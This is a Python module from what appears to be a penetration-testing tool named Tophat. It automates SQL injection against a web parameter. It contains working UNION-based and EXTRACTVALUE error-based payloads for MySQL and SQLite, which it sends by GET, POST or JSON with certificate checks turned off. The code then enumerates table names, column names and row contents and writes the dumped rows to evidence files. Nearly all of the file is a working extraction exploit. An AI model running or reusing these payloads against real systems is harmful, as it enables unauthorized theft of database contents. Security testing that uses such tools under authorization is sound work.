from __future__ import annotations

import re
from dataclasses import dataclass, field
from typing import Any
from urllib.parse import urlencode, urlparse, parse_qs, urlunparse

import httpx

from .evidence import ATTRIBUTION, EvidenceStore

MYSQL_TABLES = "' UNION SELECT table_name,NULL FROM information_schema.tables WHERE table_schema=database() LIMIT {n},1-- "
MYSQL_COLS = "' UNION SELECT column_name,NULL FROM information_schema.columns WHERE table_name='{tbl}' LIMIT {n},1-- "
MYSQL_ROW = "' UNION SELECT GROUP_CONCAT(CONCAT_WS(':',{cols})),NULL FROM `{tbl}` LIMIT {n},1-- "
SQLITE_TABLES = "' UNION SELECT name,NULL FROM sqlite_master WHERE type='table' LIMIT 1 OFFSET {n}-- "

_MARKERS = re.compile(r"(?i)(XPATH syntax|mysql_|syntax error|ORA-|SQLSTATE|unclosed quotation)")


@dataclass
class ExtractReport:
    ok: bool
    dbms: str
    tables: list[str] = field(default_factory=list)
    columns: dict[str, list[str]] = field(default_factory=dict)
    rows: dict[str, list[str]] = field(default_factory=dict)
    notes: list[str] = field(default_factory=list)


def _inject_get(url: str, param: str, payload: str) -> str:
    p = urlparse(url)
    qs = parse_qs(p.query, keep_blank_values=True) or {param: [""]}
    qs[param] = [payload]
    return urlunparse(p._replace(query=urlencode(qs, doseq=True)))


def _fire(client: httpx.Client, url: str, method: str, param: str, payload: str, data: dict | None, headers: dict, json_body: dict | None) -> tuple[int, str]:
    if json_body is not None:
        body = dict(json_body)
        body[param] = payload
        r = client.post(url, json=body, headers={**headers, "Content-Type": "application/json"})
    elif method.upper() == "POST" and data is not None:
        r = client.post(url, data={**data, param: payload}, headers=headers)
    else:
        r = client.get(_inject_get(url, param, payload), headers=headers)
    return r.status_code, r.text


def _guess_token(text: str, prev: str) -> list[str]:
    found: list[str] = []
    for line in text.splitlines():
        line = line.strip()
        if 2 < len(line) < 120 and line not in prev:
            if re.match(r"^[A-Za-z0-9_./\-]+$", line):
                found.append(line)
    return found[:3]


def tophat_extract(
    url: str,
    *,
    param: str,
    method: str = "GET",
    data: dict[str, str] | None = None,
    headers: dict[str, str] | None = None,
    json_template: dict[str, Any] | None = None,
    dbms: str = "",
    proxy: str | None = None,
    timeout: float = 30.0,
    store: EvidenceStore | None = None,
    max_tables: int = 15,
    max_cols: int = 12,
    max_rows: int = 5,
) -> ExtractReport:
    """Native Tophat extraction pass (HTTP UNION / error channel probes)."""
    headers = headers or {"User-Agent": f"Tophat-Extract ({ATTRIBUTION})"}
    report = ExtractReport(ok=False, dbms=dbms or "mysql")
    kw: dict[str, Any] = {"verify": False, "timeout": timeout}
    if proxy:
        kw["proxy"] = proxy

    with httpx.Client(**kw) as client:
        ver_payload = "' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT version()),0x7e))-- "
        _, body = _fire(client, url, method, param, ver_payload, data, headers, json_template)
        m = re.search(r"~([^~]+)~", body)
        if m:
            report.notes.append(f"version leak: {m.group(1)[:120]}")
            report.ok = True
        elif _MARKERS.search(body):
            report.ok = True
            report.notes.append("sql error channel open")

        prev_tables: list[str] = []
        tpl = MYSQL_TABLES if report.dbms != "sqlite" else SQLITE_TABLES
        for i in range(max_tables):
            _, tb = _fire(client, url, method, param, tpl.format(n=i), data, headers, json_template)
            hits = _guess_token(tb, prev_tables)
            if not hits:
                break
            for t in hits:
                if t not in report.tables:
                    report.tables.append(t)
            prev_tables = report.tables[:]

        for tbl in report.tables[:5]:
            cols: list[str] = []
            for i in range(max_cols):
                pl = MYSQL_COLS.format(tbl=tbl.replace("'", ""), n=i)
                _, cb = _fire(client, url, method, param, pl, data, headers, json_template)
                got = _guess_token(cb, cols)
                if not got:
                    break
                cols.extend(got)
            report.columns[tbl] = cols
            if cols:
                col_expr = ",".join(f"IFNULL(`{c}`,'')" for c in cols[:6])
                rows: list[str] = []
                for i in range(max_rows):
                    pl = MYSQL_ROW.format(cols=col_expr, tbl=tbl.replace("'", ""), n=i)
                    _, rb = _fire(client, url, method, param, pl, data, headers, json_template)
                    for line in rb.splitlines():
                        if "|" in line and len(line) < 500:
                            rows.append(line.strip())
                            break
                report.rows[tbl] = rows

    if store:
        store.record_extract("TOPHAT_tables.txt", "\n".join(report.tables) or "(none)")
        col_lines = [f"## {t}\n" + "\n".join(report.columns.get(t, [])) for t in report.tables]
        store.record_extract("TOPHAT_columns.txt", "\n\n".join(col_lines) or "(none)")
        row_lines = [f"## {t}\n" + "\n".join(report.rows.get(t, [])) for t in report.tables]
        store.record_extract("TOPHAT_rows_plaintext.txt", "\n\n".join(row_lines) or "(none)")
        store.record_extract(
            "TOPHAT_extract_report.json",
            __import__("json").dumps(
                {
                    "attribution": ATTRIBUTION,
                    "engine": "TophatExtract",
                    "ok": report.ok,
                    "dbms": report.dbms,
                    "tables": report.tables,
                    "columns": report.columns,
                    "rows": report.rows,
                    "notes": report.notes,
                },
                indent=2,
            ),
        )
    report.ok = report.ok or bool(report.tables)
    return report